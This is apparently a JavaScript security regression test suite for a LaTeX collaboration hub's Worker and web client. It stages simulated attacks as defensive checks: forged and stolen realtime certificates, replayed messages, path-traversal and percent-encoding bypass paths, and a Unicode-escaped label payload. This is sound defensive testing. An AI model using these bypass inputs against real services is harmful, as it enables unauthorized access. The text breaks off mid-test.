/**
 * LaTeXNC Hub — Comprehensive Automated Security & Non-Regression Test Suite (v2)
 *
 * Tests ACTUAL production code from worker/src/index.js and web/index.html (no mocked re-implementations):
 *  1. Worker: HttpOnly session cookies, fail-closed SESSION_SECRET, CSRF double-submit, /auth/pat, /auth/me
 *  2. Worker: Ownership enforcement (owner 200, collaborator 403, outsider 403, direct /api/gh repo DELETE 403,
 *     collaborator FILE DELETE .../contents/... 200)
 *  3. Worker: Strict numeric ADMIN_GITHUB_ID + server-side moderation guard (non-admin 403, admin 200)
 *  4. Worker: Fail-safe ban cache (GitHub 500 does NOT wipe cached bans; admin exempt from ban lockout)
 *  5. Worker: POST /compile requires authentication (401 without session)
 *  6. Web Client: Real safeHexColor, real extractWebZip on real binary ZIPs (valid + traversal + .github + >300 entries),
 *     real handleRealtimeMessage (mandatory nonce/seq, replay rejection, stale ts rejection, read-only patch rejection),
 *     OAuth state anti-login-CSRF, zero localStorage token writes, SHA-pinned workflows, non-regression.
 */

import assert from 'node:assert/strict';
import fs from 'node:fs';
import path from 'node:path';
import { fileURLToPath } from 'node:url';
import {
  handleRequest,
  banCache,
  rtPermCache,
  revokedSessions,
  normalizeAndValidateGhPath,
  SESSION_TTL_SEC,
  RT_CERT_TTL_MS,
  BAN_CACHE_MAX_STALE_MS,
} from '../worker/src/index.js';

const __dirname = path.dirname(fileURLToPath(import.meta.url));
const ROOT = path.resolve(__dirname, '..');

let passed = 0;
let failed = 0;

async function test(name, fn) {
  try {
    await fn();
    passed++;
    console.log(`  PASS  ${name}`);
  } catch (err) {
    failed++;
    console.error(`  FAIL  ${name}\n        ${err && err.stack ? err.stack.split('\n').slice(0, 4).join('\n        ') : err}`);
  }
}

const WORKER_ORIGIN = 'https://latexnc-authf4e.naim-chaara.workers.dev';
const MOCK_ENV = {
  ALLOWED_ORIGINS: WORKER_ORIGIN,
  HUB_ORG: 'naim-latexnc',
  HUB_REPO: 'latexnc-hub',
  ADMIN_GITHUB_ID: '1001',
  GITHUB_CLIENT_ID: 'test-client-id',
  GITHUB_CLIENT_SECRET: 'test-client-secret',
  SESSION_SECRET: '0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef',
};

const origFetch = globalThis.fetch;
let deleteCalls = [];
let patchCalls = [];
let simulateBanApiError = false;
let simulateMultiPageBans = false;
let simulateRevokedPeer = false;

function installMockGitHub() {
  deleteCalls = [];
  patchCalls = [];
  simulateBanApiError = false;
  simulateMultiPageBans = false;
  simulateRevokedPeer = false;
  banCache.logins = new Set();
  banCache.fetchedAt = 0;
  banCache.lastAttemptAt = 0;
  rtPermCache.clear();
  revokedSessions.clear();

  globalThis.fetch = async (url, opts = {}) => {
    const u = String(url);
    const method = (opts.method || 'GET').toUpperCase();
    const auth = (opts.headers && (opts.headers.Authorization || opts.headers.authorization)) || '';
    const token = auth.replace(/^Bearer\s+/i, '');

    if (u === 'https://github.com/login/oauth/access_token') {
      const b = JSON.parse(opts.body || '{}');
      if (b.code === 'valid_owner_code') {
        return new Response(JSON.stringify({ access_token: 'tok_owner', scope: 'repo read:org' }), {
          status: 200, headers: { 'Content-Type': 'application/json' },
        });
      }
      return new Response(JSON.stringify({ error: 'bad_verification_code' }), { status: 200 });
    }

    const users = {
      tok_owner: { id: 1001, login: 'alice-owner', name: 'Alice' },
      tok_collab: { id: 2002, login: 'bob-editor', name: 'Bob' },
      tok_ro: { id: 2505, login: 'charlie-ro', name: 'Charlie' },
      tok_outsider: { id: 3003, login: 'eve-outsider', name: 'Eve' },
      tok_banned: { id: 4004, login: 'mallory-banned', name: 'Mallory' },
      tok_page2_banned: { id: 4005, login: 'zoe-page2', name: 'Zoe' },
      tok_spoof_target: { id: 4006, login: 'innocent-user', name: 'Innocent' },
    };
    const caller = users[token];

    if (u === 'https://api.github.com/user') {
      if (!caller) return new Response(JSON.stringify({ message: 'Bad credentials' }), { status: 401 });
      return new Response(JSON.stringify(caller), { status: 200, headers: { 'Content-Type': 'application/json' } });
    }
    if (u.includes('/issues?state=open&labels=banned')) {
      if (simulateBanApiError) {
        return new Response(JSON.stringify({ message: 'API rate limit exceeded' }), { status: 403, headers: { 'Content-Type': 'application/json' } });
      }
      if (simulateMultiPageBans) {
        if (u.includes('page=2')) {
          return new Response(JSON.stringify([
            { title: 'Ban @zoe-page2', user: { id: 1001, login: 'alice-owner' } },
          ]), { status: 200, headers: { 'Content-Type': 'application/json' } });
        }
        // Page 1: 100 admin bans + 1 forged ban authored by non-admin (id: 9999) + Link rel="next"
        const page1 = Array.from({ length: 100 }, (_, i) => ({
          title: `Ban @spammer${i}`, user: { id: 1001, login: 'alice-owner' },
        }));
        page1.push({ title: 'Ban @innocent-user', user: { id: 9999, login: 'random-troll' } });
        return new Response(JSON.stringify(page1), {
          status: 200,
          headers: {
            'Content-Type': 'application/json',
            Link: '<https://api.github.com/repos/naim-latexnc/latexnc-hub/issues?state=open&labels=banned&per_page=100&page=2>; rel="next"',
          },
        });
      }
      // Include admin-authored bans + forged non-admin ban on innocent-user
      return new Response(JSON.stringify([
        { title: 'Ban @mallory-banned', user: { id: 1001, login: 'alice-owner' } },
        { title: 'Ban @alice-owner', user: { id: 1001, login: 'alice-owner' } },
        { title: 'Ban @innocent-user', user: { id: 9999, login: 'random-troll' } },
      ]), {
        status: 200, headers: { 'Content-Type': 'application/json' },
      });
    }
    if (u.match(/\/repos\/alice-owner\/thesis-tex\/collaborators\/([^/]+)\/permission$/)) {
      const targetUser = u.split('/').slice(-2)[0];
      if (simulateRevokedPeer) return new Response(JSON.stringify({ permission: 'none' }), { status: 200, headers: { 'Content-Type': 'application/json' } });
      const perm = targetUser === 'bob-editor' ? 'write' : targetUser === 'charlie-ro' ? 'read' : 'none';
      return new Response(JSON.stringify({ permission: perm }), { status: 200, headers: { 'Content-Type': 'application/json' } });
    }
    if (u === 'https://api.github.com/repos/alice-owner/thesis-tex' && method === 'GET') {
      if (!caller) return new Response(JSON.stringify({ message: 'Not Found' }), { status: 404 });
      return new Response(JSON.stringify({
        name: 'thesis-tex',
        full_name: 'alice-owner/thesis-tex',
        owner: { login: 'alice-owner' },
        permissions: {
          admin: caller.login === 'alice-owner',
          push: caller.login === 'alice-owner' || caller.login === 'bob-editor',
          pull: caller.login !== 'eve-outsider',
        },
      }), { status: 200, headers: { 'Content-Type': 'application/json' } });
    }
    if (u === 'https://api.github.com/repos/alice-owner/thesis-tex' && method === 'PATCH') {
      patchCalls.push(JSON.parse(opts.body || '{}'));
      return new Response(JSON.stringify({ name: 'thesis-tex' }), { status: 200, headers: { 'Content-Type': 'application/json' } });
    }
    if (u === 'https://api.github.com/repos/alice-owner/thesis-tex' && method === 'DELETE') {
      deleteCalls.push({ caller: caller && caller.login, u });
      return new Response(null, { status: 204 });
    }
    return new Response(JSON.stringify({ ok: true }), { status: 200, headers: { 'Content-Type': 'application/json' } });
  };
}

function extractCookiesFromResp(res) {
  const raw = res.headers.getSetCookie ? res.headers.getSetCookie() : [res.headers.get('set-cookie') || ''];
  return raw.map((c) => c.split(';')[0]).filter(Boolean).join('; ');
}

console.log('\n=== 1. Worker: HttpOnly Cookies, CSRF, Fail-Closed Secret & Admin Lock ===');
installMockGitHub();

let ownerCookieHeader = '';
let ownerCsrf = '';

await test('POST /auth/exchange FAILS CLOSED (500) when SESSION_SECRET is missing', async () => {
  const req = new Request('https://latexnc-authf4e.naim-chaara.workers.dev/auth/exchange', {
    method: 'POST',
    headers: { Origin: WORKER_ORIGIN, 'Content-Type': 'application/json' },
    body: JSON.stringify({ code: 'valid_owner_code' }),
  });
  const res = await handleRequest(req, { ...MOCK_ENV, SESSION_SECRET: '' });
  assert.equal(res.status, 500);
  const body = await res.json();
  assert.equal(body.error, 'SERVER_MISCONFIGURED');
});

await test('POST /auth/exchange sets HttpOnly+Secure+SameSite=Strict __Host- cookie, never returns access_token, sets numeric admin', async () => {
  const req = new Request(`${WORKER_ORIGIN}/auth/exchange`, {
    method: 'POST',
    headers: { Origin: WORKER_ORIGIN, 'Content-Type': 'application/json' },
    body: JSON.stringify({ code: 'valid_owner_code' }),
  });
  const res = await handleRequest(req, MOCK_ENV);
  assert.equal(res.status, 200);
  const setCookies = res.headers.getSetCookie ? res.headers.getSetCookie() : [res.headers.get('set-cookie') || ''];
  assert.ok(setCookies.some((c) => c.startsWith('__Host-lnc_sess=') && c.includes('HttpOnly') && c.includes('Secure') && c.includes('SameSite=Strict') && c.includes('Path=/') && !/Domain=/i.test(c)));
  const body = await res.json();
  assert.equal(body.ok, true);
  assert.equal(body.access_token, undefined, 'Raw GitHub token must NEVER be returned to browser');
  assert.equal(body.isSiteAdmin, true, 'Numeric ADMIN_GITHUB_ID (1001) must be site admin even if listed in ban issue');
  assert.ok(body.csrfToken && body.csrfToken.length >= 32);
  ownerCookieHeader = extractCookiesFromResp(res);
  ownerCsrf = body.csrfToken;
});

await test('GET /auth/me restores session cleanly from HttpOnly cookie without exposing token', async () => {
  const req = new Request('https://latexnc-authf4e.naim-chaara.workers.dev/auth/me', {
    method: 'GET',
    headers: { Origin: WORKER_ORIGIN, Cookie: ownerCookieHeader },
  });
  const res = await handleRequest(req, MOCK_ENV);
  assert.equal(res.status, 200);
  const body = await res.json();
  assert.equal(body.authenticated, true);
  assert.equal(body.user.login, 'alice-owner');
  assert.equal(body.isSiteAdmin, true);
  assert.equal(body.token, undefined);
});

await test('POST /auth/pat seals manual PAT into HttpOnly cookie (non-admin gets isSiteAdmin: false)', async () => {
  const req = new Request('https://latexnc-authf4e.naim-chaara.workers.dev/auth/pat', {
    method: 'POST',
    headers: { Origin: WORKER_ORIGIN, 'Content-Type': 'application/json' },
    body: JSON.stringify({ token: 'tok_collab' }),
  });
  const res = await handleRequest(req, MOCK_ENV);
  assert.equal(res.status, 200);
  const body = await res.json();
  assert.equal(body.ok, true);
  assert.equal(body.isSiteAdmin, false);
  assert.equal(body.access_token, undefined);
});

await test('Cookie-authenticated DELETE without X-LaTeXNC-CSRF is rejected (403 CSRF_TOKEN_MISMATCH)', async () => {
  deleteCalls = [];
  const req = new Request('https://latexnc-authf4e.naim-chaara.workers.dev/api/projects/alice-owner/thesis-tex', {
    method: 'DELETE',
    headers: { Origin: WORKER_ORIGIN, Cookie: ownerCookieHeader },
  });
  const res = await handleRequest(req, MOCK_ENV);
  assert.equal(res.status, 403);
  const body = await res.json();
  assert.equal(body.error, 'CSRF_TOKEN_MISMATCH');
  assert.equal(deleteCalls.length, 0);
});

await test('Cookie-authenticated owner DELETE WITH valid X-LaTeXNC-CSRF succeeds (200)', async () => {
  deleteCalls = [];
  const req = new Request('https://latexnc-authf4e.naim-chaara.workers.dev/api/projects/alice-owner/thesis-tex', {
    method: 'DELETE',
    headers: { Origin: WORKER_ORIGIN, Cookie: ownerCookieHeader, 'X-LaTeXNC-CSRF': ownerCsrf },
  });
  const res = await handleRequest(req, MOCK_ENV);
  assert.equal(res.status, 200);
  assert.equal(deleteCalls.length, 1);
});

console.log('\n=== 2. Worker: Ownership, Moderation Guard, Fail-Safe Ban Cache & /compile Auth ===');

await test('Collaborator editor CANNOT delete someone else\'s repo (403 FORBIDDEN_NOT_OWNER)', async () => {
  deleteCalls = [];
  const req = new Request('https://latexnc-authf4e.naim-chaara.workers.dev/api/projects/alice-owner/thesis-tex', {
    method: 'DELETE',
    headers: { Origin: WORKER_ORIGIN, Authorization: 'Bearer tok_collab' },
  });
  const res = await handleRequest(req, MOCK_ENV);
  assert.equal(res.status, 403);
  assert.equal((await res.json()).error, 'FORBIDDEN_NOT_OWNER');
  assert.equal(deleteCalls.length, 0);
});

await test('Direct DELETE /api/gh/repos/:owner/:repo bypass is hard-blocked (403)', async () => {
  const req = new Request('https://latexnc-authf4e.naim-chaara.workers.dev/api/gh/repos/alice-owner/thesis-tex', {
    method: 'DELETE',
    headers: { Origin: WORKER_ORIGIN, Authorization: 'Bearer tok_collab' },
  });
  const res = await handleRequest(req, MOCK_ENV);
  assert.equal(res.status, 403);
  assert.equal((await res.json()).error, 'USE_PROJECT_DELETE_ENDPOINT');
});

await test('Collaborator CAN delete a file inside a shared repo (DELETE /api/gh/repos/.../contents/chapters/old.tex -> 200)', async () => {
  const req = new Request('https://latexnc-authf4e.naim-chaara.workers.dev/api/gh/repos/alice-owner/thesis-tex/contents/chapters/old.tex', {
    method: 'DELETE',
    headers: { Origin: WORKER_ORIGIN, Authorization: 'Bearer tok_collab', 'Content-Type': 'application/json' },
    body: JSON.stringify({ message: 'delete file', sha: 'abc123' }),
  });
  const res = await handleRequest(req, MOCK_ENV);
  assert.equal(res.status, 200);
});

await test('Non-admin CANNOT apply moderation ban labels via /api/gh/* (403 FORBIDDEN_NOT_ADMIN)', async () => {
  const req = new Request('https://latexnc-authf4e.naim-chaara.workers.dev/api/gh/repos/naim-latexnc/latexnc-hub/issues/12/labels', {
    method: 'POST',
    headers: { Origin: WORKER_ORIGIN, Authorization: 'Bearer tok_collab', 'Content-Type': 'application/json' },
    body: JSON.stringify({ labels: ['banned'] }),
  });
  const res = await handleRequest(req, MOCK_ENV);
  assert.equal(res.status, 403);
  assert.equal((await res.json()).error, 'FORBIDDEN_NOT_ADMIN');
});

await test('Numeric site admin CAN apply moderation ban labels via /api/gh/* (200)', async () => {
  const req = new Request('https://latexnc-authf4e.naim-chaara.workers.dev/api/gh/repos/naim-latexnc/latexnc-hub/issues/12/labels', {
    method: 'POST',
    headers: { Origin: WORKER_ORIGIN, Cookie: ownerCookieHeader, 'X-LaTeXNC-CSRF': ownerCsrf, 'Content-Type': 'application/json' },
    body: JSON.stringify({ labels: ['banned'] }),
  });
  const res = await handleRequest(req, MOCK_ENV);
  assert.equal(res.status, 200);
});

await test('Fail-safe warm ban cache: GitHub 403/rate-limit error does NOT wipe previously cached banned users (within maxStaleMs)', async () => {
  banCache.fetchedAt = Date.now() - 90_000; // 90s old (stale past 60s TTL, still within 5 min maxStaleMs)
  banCache.lastAttemptAt = 0;
  simulateBanApiError = true;
  const req = new Request('https://latexnc-authf4e.naim-chaara.workers.dev/api/gh/repos/alice-owner/thesis-tex', {
    method: 'GET',
    headers: { Origin: WORKER_ORIGIN, Authorization: 'Bearer tok_banned' },
  });
  const res = await handleRequest(req, MOCK_ENV);
  assert.equal(res.status, 403);
  assert.equal((await res.json()).error, 'USER_BANNED');
  simulateBanApiError = false;
});

await test('Fail-closed COLD-START ban check: empty cache + GitHub error returns 503 BAN_CHECK_UNAVAILABLE for non-admins (admin still allowed)', async () => {
  banCache.logins = new Set();
  banCache.fetchedAt = 0;
  banCache.lastAttemptAt = 0;
  simulateBanApiError = true;

  const reqUser = new Request('https://latexnc-authf4e.naim-chaara.workers.dev/api/gh/repos/alice-owner/thesis-tex', {
    method: 'GET',
    headers: { Origin: WORKER_ORIGIN, Authorization: 'Bearer tok_banned' },
  });
  const resUser = await handleRequest(reqUser, MOCK_ENV);
  assert.equal(resUser.status, 503);
  assert.equal((await resUser.json()).error, 'BAN_CHECK_UNAVAILABLE');

  const reqAdmin = new Request('https://latexnc-authf4e.naim-chaara.workers.dev/api/gh/repos/alice-owner/thesis-tex', {
    method: 'GET',
    headers: { Origin: WORKER_ORIGIN, Cookie: ownerCookieHeader },
  });
  const resAdmin = await handleRequest(reqAdmin, MOCK_ENV);
  assert.equal(resAdmin.status, 200);

  simulateBanApiError = false;
  banCache.lastAttemptAt = 0;
  await handleRequest(new Request('https://latexnc-authf4e.naim-chaara.workers.dev/api/gh/repos/alice-owner/thesis-tex', {
    method: 'GET',
    headers: { Origin: WORKER_ORIGIN, Authorization: 'Bearer tok_collab' },
  }), MOCK_ENV);
});

await test('POST /compile rejects unauthenticated callers (401 UNAUTHENTICATED)', async () => {
  const req = new Request('https://latexnc-authf4e.naim-chaara.workers.dev/compile', {
    method: 'POST',
    headers: { Origin: WORKER_ORIGIN },
    body: 'dummy',
  });
  const res = await handleRequest(req, MOCK_ENV);
  assert.equal(res.status, 401);
});

await test('Cryptographic RT Impersonation Test (Worker /api/rt/ticket + /api/rt/verify + real ECDSA P-256 handleRealtimeMessage)', async () => {
  // Generate real ECDSA P-256 keypairs for Bob (writer) and Charlie (read-only)
  const bobKp = await crypto.subtle.generateKey({ name: 'ECDSA', namedCurve: 'P-256' }, true, ['sign', 'verify']);
  const bobPubJwk = await crypto.subtle.exportKey('jwk', bobKp.publicKey);
  const charlieKp = await crypto.subtle.generateKey({ name: 'ECDSA', namedCurve: 'P-256' }, true, ['sign', 'verify']);
  const charliePubJwk = await crypto.subtle.exportKey('jwk', charlieKp.publicKey);

  // Worker issues certified role tickets
  const bobTktRes = await handleRequest(new Request('https://latexnc-authf4e.naim-chaara.workers.dev/api/rt/ticket', {
    method: 'POST',
    headers: { Origin: WORKER_ORIGIN, Authorization: 'Bearer tok_collab', 'Content-Type': 'application/json' },
    body: JSON.stringify({ owner: 'alice-owner', repo: 'thesis-tex', pubJwk: bobPubJwk }),
  }), MOCK_ENV);
  assert.equal(bobTktRes.status, 200);
  const bobTkt = await bobTktRes.json();
  assert.equal(bobTkt.role, 'write');

  const charlieTktRes = await handleRequest(new Request('https://latexnc-authf4e.naim-chaara.workers.dev/api/rt/ticket', {
    method: 'POST',
    headers: { Origin: WORKER_ORIGIN, Authorization: 'Bearer tok_ro', 'Content-Type': 'application/json' },
    body: JSON.stringify({ owner: 'alice-owner', repo: 'thesis-tex', pubJwk: charliePubJwk }),
  }), MOCK_ENV);
  assert.equal(charlieTktRes.status, 200);
  const charlieTkt = await charlieTktRes.json();
  assert.equal(charlieTkt.role, 'read');

  // Helper to sign a realtime envelope
  const signEnv = async (privKey, certStr, certSig, obj) => {
    const payloadStr = JSON.stringify(obj);
    const sigBuf = await crypto.subtle.sign({ name: 'ECDSA', hash: 'SHA-256' }, privKey, new TextEncoder().encode(payloadStr));
    const sig = Buffer.from(sigBuf).toString('base64');
    return { payloadStr, sig, certStr, certSig };
  };

  // Load REAL production handleRealtimeMessage + replay persistence from web/index.html
  const webSrc = fs.readFileSync(path.join(ROOT, 'web', 'index.html'), 'utf8');
  const getFn = (sig) => {
    const s = webSrc.indexOf(sig);
    let i = webSrc.indexOf('{', s), d = 0;
    for (; i < webSrc.length; i++) {
      if (webSrc[i] === '{') d++;
      else if (webSrc[i] === '}') { d--; if (d === 0) return webSrc.slice(s, i + 1); }
    }
    throw new Error(sig);
  };
  const memStore = new Map();
  const mockSessionStorage = { getItem: (k) => memStore.get(k) || null, setItem: (k, v) => memStore.set(k, v) };
  const b64ToBytes = (b64) => new Uint8Array(Buffer.from(b64, 'base64'));
  const verifyViaWorker = async (certStr, certSig) => {
    const r = await handleRequest(new Request('https://latexnc-authf4e.naim-chaara.workers.dev/api/rt/verify', {
      method: 'POST',
      headers: { Origin: WORKER_ORIGIN, Cookie: ownerCookieHeader, 'X-LaTeXNC-CSRF': ownerCsrf, 'Content-Type': 'application/json' },
      body: JSON.stringify({ certStr, certSig }),
    }), MOCK_ENV);
    const d = await r.json();
    if (!d.valid) return null;
    const pubKey = await crypto.subtle.importKey('jwk', d.cert.pubJwk, { name: 'ECDSA', namedCurve: 'P-256' }, false, ['verify']);
    return { valid: true, cert: d.cert, pubKey };
  };

  const makeReceiver = () => {
    const applied = [];
    const rt = { clientId: 'alice-client', topic: 'latexnc/rt2/testroom', repoKey: 'alice-owner/thesis-tex', peers: new Map(), seenNonces: new Set(), lastSeqByClient: new Map(), clientIdOwner: new Map() };
    const st = { activeFile: 'main.tex', fileCache: new Map() };
    const code = `${getFn('function safeHexColor(c)')}\n${getFn('function loadRtReplayState(topic)')}\n${getFn('function saveRtReplayState(topic, nonces, seqs)')}\n${getFn('async function handleRealtimeMessage(envelope)')}\nreturn { handleRealtimeMessage, loadRtReplayState };`;
    const fns = new Function(
      'rt', 'state', 'sessionStorage', 'b64ToBytes', 'verifyPeerCertViaWorker', 'renderLivePeers', 'renderRemoteCursors', 'applyRemoteTextSmart', 'refreshProjectFiles',
      code,
    )(rt, st, mockSessionStorage, b64ToBytes, verifyViaWorker, () => {}, () => {}, (t) => applied.push(t), () => {});
    const loaded = fns.loadRtReplayState(rt.topic);
    rt.seenNonces = loaded.nonces;
    rt.lastSeqByClient = loaded.seqs;
    return { handle: fns.handleRealtimeMessage, applied, rt };
  };

  const rx1 = makeReceiver();
  const now = Date.now();

  // Attack A: Charlie (read-only) tries to send a patch under his own cert -> REJECTED (role === 'read')
  await rx1.handle(await signEnv(charlieKp.privateKey, charlieTkt.certStr, charlieTkt.certSig, {
    clientId: 'c1', type: 'patch', file: 'main.tex', text: 'ro-hack-A', ts: now, nonce: 'aaaa1111bbbb2222', seq: 1,
  }));
  assert.equal(rx1.applied.length, 0, 'Attack A: read-only cert must not apply patch');

  // Attack B: Charlie FORGES a cert claiming login:'bob-editor', role:'write' with Charlie's pubJwk -> REJECTED by Worker HMAC!
  const forgedCertStr = JSON.stringify({ login: 'bob-editor', userId: 2002, role: 'write', repo: 'alice-owner/thesis-tex', pubJwk: charliePubJwk, exp: now + 3600000 });
  await rx1.handle(await signEnv(charlieKp.privateKey, forgedCertStr, charlieTkt.certSig, {
    clientId: 'c1', type: 'patch', file: 'main.tex', text: 'forged-cert-B', ts: now, nonce: 'bbbb2222cccc3333', seq: 2,
  }));
  assert.equal(rx1.applied.length, 0, 'Attack B: forged writer cert must be rejected');

  // Attack C: Charlie STEALS Bob's genuine writer cert and signs a fake patch with Charlie's private key -> REJECTED by ECDSA!
  await rx1.handle(await signEnv(charlieKp.privateKey, bobTkt.certStr, bobTkt.certSig, {
    clientId: 'b1', type: 'patch', file: 'main.tex', text: 'stolen-cert-C', ts: now, nonce: 'cccc3333dddd4444', seq: 1,
  }));
  assert.equal(rx1.applied.length, 0, 'Attack C: stolen writer cert with wrong ECDSA signature must be rejected');

  // Legitimate: Bob (certified writer) signs a valid patch with Bob's ECDSA private key -> ACCEPTED!
  const validBobEnv = await signEnv(bobKp.privateKey, bobTkt.certStr, bobTkt.certSig, {
    clientId: 'b1', type: 'patch', file: 'main.tex', text: 'legit-bob-edit', ts: now, nonce: 'dddd4444eeee5555', seq: 1,
  });
  await rx1.handle(validBobEnv);
  assert.deepEqual(rx1.applied, ['legit-bob-edit']);

  // Attack D (v4): Charlie tries to hijack Bob's clientId ('b1') and inject a huge seq (999999) -> REJECTED, and Bob's seq=2 still works!
  await rx1.handle(await signEnv(charlieKp.privateKey, charlieTkt.certStr, charlieTkt.certSig, {
    clientId: 'b1', type: 'presence', file: 'main.tex', ts: now, nonce: 'ffff666677778888', seq: 999999,
  }));
  const validBobSeq2 = await signEnv(bobKp.privateKey, bobTkt.certStr, bobTkt.certSig, {
    clientId: 'b1', type: 'patch', file: 'main.tex', text: 'legit-bob-seq2', ts: now, nonce: '99990000aaaa1111', seq: 2,
  });
  await rx1.handle(validBobSeq2);
  assert.deepEqual(rx1.applied, ['legit-bob-edit', 'legit-bob-seq2'], 'Bob seq=2 must NOT be poisoned by hijacked clientId');

  // Persistent anti-replay across reconnect: new receiver instance reloads sessionStorage -> REPLAY REJECTED!
  const rx2 = makeReceiver();
  await rx2.handle(validBobEnv);
  assert.equal(rx2.applied.length, 0, 'Replay after reconnect must be rejected via persisted sessionStorage');
});

console.log('\n=== 2b. v4 Hardening Tests (Whitelist, Unicode Bypass, Ban Pagination/TTL, RT Certs, Sessions) ===');

await test('v4 Proxy Whitelist & Normalization blocks /repositories/*, %2F, %2D, .., trailing /, transfer, PATCH repo, /user/*', async () => {
  // Raw '..' and '%2e%2e' segments (before WHATWG URL normalization) must be rejected by normalizeAndValidateGhPath
  assert.equal(normalizeAndValidateGhPath('/repos/alice-owner/thesis-tex/../other').ok, false);
  assert.equal(normalizeAndValidateGhPath('/repos/alice-owner/thesis-tex/%2e%2e/other').ok, false);
  assert.equal(normalizeAndValidateGhPath('/repos/alice-owner/./thesis-tex').ok, false);

  const blocked = [
    ['GET', '/api/gh/repositories/12345/issues'],
    ['POST', '/api/gh/repos/naim-latexnc/latexnc-hub/issues/1%2Flabels'],
    ['GET', '/api/gh/repos/naim%2Dlatexnc/latexnc-hub'],
    ['GET', '/api/gh/repos/alice-owner/thesis-tex/%252e%252e/other'],
    ['GET', '/api/gh/repos/alice-owner/thesis-tex/'],
    ['POST', '/api/gh/repos/alice-owner/thesis-tex/transfer'],
    ['PATCH', '/api/gh/repos/alice-owner/thesis-tex'],
    ['GET', '/api/gh/user'],
    ['GET', '/api/gh/user/repos'],
    ['POST', '/api/gh/user/keys'],
  ];
  for (const [method, p] of blocked) {
    const req = new Request(`https://latexnc-authf4e.naim-chaara.workers.dev${p}`, {
      method,
      headers: { Origin: WORKER_ORIGIN, Authorization: 'Bearer tok_collab', 'Content-Type': 'application/json' },
      body: ['POST', 'PATCH', 'PUT'].includes(method) ? '{}' : undefined,
    });
    const res = await handleRequest(req, MOCK_ENV);
    assert.ok(res.status === 400 || res.status === 403, `Expected 400/403 for ${method} ${p}, got ${res.status}`);
  }
});

await test('v4 Moderation Guard blocks Unicode JSON escape bypass ("ban\\u006eed") and invalid JSON', async () => {
  const unicodePayload = '{"title":"hello","labels":["ban\\u006eed"]}';
  const req = new Request('https://latexnc-authf4e.naim-chaara.workers.dev/api/gh/repos/naim-latexnc/latexnc-hub/issues', {
    method: 'POST',
    headers: { Origin: WORKER_ORIGIN, Authorization: 'Bearer tok_collab', 'Content-Type': 'application/json' },
    body: unicodePayload,
  });
  const res = await handleRequest(req, MOCK_ENV);
  assert.equal(res.status, 403);
  assert.equal((await res.json()).error, 'FORBIDDEN_NOT_ADMIN');

  const badJsonReq = new Request('https://latexnc-authf4e.naim-chaara.workers.dev/api/gh/repos/naim-latexnc/latexnc-hub/issues', {
    method: 'POST',
    headers: { Origin: WORKER_ORIGIN, Authorization: 'Bearer tok_collab', 'Content-Type': 'application/json' },
    body: '{invalid-json',
  });
  const badRes = await handleRequest(badJsonReq, MOCK_ENV);
  assert.equal(badRes.status, 400);
});

await test('v4 Ban System: full pagination >100, author verified against ADMIN_GITHUB_ID, and maxStaleMs fail-closed 503', async () => {
  banCache.logins = new Set();
  banCache.fetchedAt = 0;
  banCache.lastAttemptAt = 0;
  simulateMultiPageBans = true;

  // User banned on page 2 (>100th issue) MUST be blocked (403)
  const rPage2 = await handleRequest(new Request('https://latexnc-authf4e.naim-chaara.workers.dev/api/gh/repos/alice-owner/thesis-tex', {
    method: 'GET',
    headers: { Origin: WORKER_ORIGIN, Authorization: 'Bearer tok_page2_banned' },
  }), MOCK_ENV);
  assert.equal(rPage2.status, 403);
  assert.equal((await rPage2.json()).error, 'USER_BANNED');

  // User targeted by a forged ban issue authored by non-admin (id: 9999) MUST NOT be banned (200)
  const rInnocent = await handleRequest(new Request('https://latexnc-authf4e.naim-chaara.workers.dev/api/gh/repos/alice-owner/thesis-tex', {
    method: 'GET',
    headers: { Origin: WORKER_ORIGIN, Authorization: 'Bearer tok_spoof_target' },
  }), MOCK_ENV);
  assert.equal(rInnocent.status, 200);

  // Prolonged outage exceeding BAN_CACHE_MAX_STALE_MS -> MUST fail closed (503) even with warm cache
  simulateMultiPageBans = false;
  simulateBanApiError = true;
  banCache.fetchedAt = Date.now() - (BAN_CACHE_MAX_STALE_MS + 10_000);
  banCache.lastAttemptAt = 0;
  const rStale = await handleRequest(new Request('https://latexnc-authf4e.naim-chaara.workers.dev/api/gh/repos/alice-owner/thesis-tex', {
    method: 'GET',
    headers: { Origin: WORKER_ORIGIN, Authorization: 'Bearer tok_collab' },
  }), MOCK_ENV);
  assert.equal(rStale.status, 503);
  assert.equal((await rStale.json()).error, 'BAN_CHECK_UNAVAILABLE');
  simulateBanApiError = false;
  banCache.lastAttemptAt = 0;
  // Re-warm cache
  await handleRequest(new Request('https://latexnc-authf4e.naim-chaara.workers.dev/api/gh/repos/alice-owner/thesis-tex', {
    method: 'GET',
    headers: { Origin: WORKER_ORIGIN, Authorization: 'Bearer tok_collab' },
  }), MOCK_ENV);
});

await test('v4 RT Certs: 5-10 min TTL, /api/rt/verify re-checks revoked permissions, client pos/neg 45s cache, non-extractable ECDSA', async () => {
  assert.ok(RT_CERT_TTL_MS >= 5 * 60_000 && RT_CERT_TTL_MS <= 10 * 60_000, 'RT cert TTL must be 5-10 minutes');
  const kp = await crypto.subtle.generateKey({ name: 'ECDSA', namedCurve: 'P-256' }, false, ['sign', 'verify']);
  assert.equal(kp.privateKey.extractable, false, 'ECDSA privateKey must be non-extractable');
  const pubJwk = await crypto.subtle.exportKey('jwk', kp.publicKey);

  const tRes = await handleRequest(new Request('https://latexnc-authf4e.naim-chaara.workers.dev/api/rt/ticket', {
    method: 'POST',
    headers: { Origin: WORKER_ORIGIN, Authorization: 'Bearer tok_collab', 'Content-Type': 'application/json' },
    body: JSON.stringify({ owner: 'alice-owner', repo: 'thesis-tex', pubJwk }),
  }), MOCK_ENV);
  const tkt = await tRes.json();
  assert.equal(tkt.ok, true);
  assert.ok(tkt.exp - Date.now() <= 10 * 60_000);

  // Revoke Bob's repo permission -> clear 25s perm cache and /api/rt/verify MUST reject previously valid cert!
  rtPermCache.clear();
  simulateRevokedPeer = true;
  const vRes = await handleRequest(new Request('https://latexnc-authf4e.naim-chaara.workers.dev/api/rt/verify', {
    method: 'POST',
    headers: { Origin: WORKER_ORIGIN, Cookie: ownerCookieHeader, 'X-LaTeXNC-CSRF': ownerCsrf, 'Content-Type': 'application/json' },
    body: JSON.stringify({ certStr: tkt.certStr, certSig: tkt.certSig }),
  }), MOCK_ENV);
  const vd = await vRes.json();
  assert.equal(vd.valid, false);
  assert.equal(vd.reason, 'WRITE_REVOKED');
  simulateRevokedPeer = false;

  // Test REAL client verifyPeerCertViaWorker 45s positive cache & negative cache (prevents flooding /api/rt/verify)
